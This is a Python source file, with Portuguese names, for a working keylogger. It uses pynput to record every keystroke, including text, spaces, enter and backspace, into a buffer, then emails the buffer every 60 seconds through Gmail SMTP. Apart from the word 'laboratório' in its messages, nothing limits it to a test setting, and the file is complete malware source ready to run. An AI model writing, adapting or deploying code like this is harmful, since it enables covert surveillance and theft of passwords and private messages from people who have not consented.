from email.mime.text import MIMEText
import os
import smtplib
from threading import Lock, Timer
from pynput import keyboard

INTERVALO_SEGUNDOS = 60
MAX_BUFFER_CHARS = 50_000

EMAIL_ORIGEM = os.getenv("SEU_EMAIL_ORIGEM")
EMAIL_DESTINO = os.getenv("SEU_EMAIL_DESTINO")
SENHA_EMAIL = os.getenv("SUA_SENHA_EMAIL")

buffer_lock = Lock()
log_buffer: list[str] = []
timer_envio: Timer | None = None
ativo = True


def montar_e_enviar_email(conteudo: str) -> None:
    if not SENHA_EMAIL:
        raise ValueError("Defina a variável de ambiente SUA_SENHA_EMAIL antes de enviar.")

    msg = MIMEText(conteudo, _charset="utf-8")
    msg["Subject"] = "Dados capturados pelo laboratório"
    msg["From"] = EMAIL_ORIGEM
    msg["To"] = EMAIL_DESTINO

    with smtplib.SMTP("smtp.gmail.com", 587, timeout=15) as server:
        server.starttls()
        server.login(EMAIL_ORIGEM, SENHA_EMAIL)
        server.send_message(msg)


def ciclo_envio() -> None:
    global timer_envio

    if not ativo:
        return

    conteudo_para_enviar = ""
    with buffer_lock:
        if log_buffer:
            conteudo_para_enviar = "".join(log_buffer)
            log_buffer.clear()

    if conteudo_para_enviar:
        try:
            montar_e_enviar_email(conteudo_para_enviar)
        except Exception as erro:
            print(f"[AVISO] Falha ao enviar e-mail: {erro}")
            # Reinsere no buffer caso não tenha sido enviado (respeitando limite)
            with buffer_lock:
                recolocado = conteudo_para_enviar + "".join(log_buffer)
                log_buffer.clear()
                log_buffer.append(recolocado[-MAX_BUFFER_CHARS:])

    if ativo:
        timer_envio = Timer(INTERVALO_SEGUNDOS, ciclo_envio)
        timer_envio.daemon = True
        timer_envio.start()


def formatar_tecla(key) -> str:
    char = getattr(key, "char", None)
    if char is not None:
        return char

    if key == keyboard.Key.space:
        return " "
    if key == keyboard.Key.enter:
        return "\n"
    if key == keyboard.Key.tab:
        return "\t"
    if key == keyboard.Key.backspace:
        return "[<]"

    return ""


def on_press(key) -> None:
    try:
        trecho = formatar_tecla(key)
        if trecho:
            with buffer_lock:
                log_buffer.append(trecho)
                atual = "".join(log_buffer)
                if len(atual) > MAX_BUFFER_CHARS:
                    log_buffer.clear()
                    log_buffer.append(atual[-MAX_BUFFER_CHARS:])
    except Exception as erro:
        print(f"[ERRO_CALLBACK] {erro}")


def main() -> None:
    global ativo, timer_envio

    print("Laboratório iniciado. Envio periódico ativo.")
    print("Pressione Ctrl + C no terminal para encerrar.")

    timer_envio = Timer(INTERVALO_SEGUNDOS, ciclo_envio)
    timer_envio.daemon = True
    timer_envio.start()

    try:
        with keyboard.Listener(on_press=on_press) as listener:
            listener.join()
    except KeyboardInterrupt:
        print("\nEncerrando laboratório...")
    finally:
        ativo = False
        if timer_envio is not None:
            timer_envio.cancel()


if __name__ == "__main__":
    main()
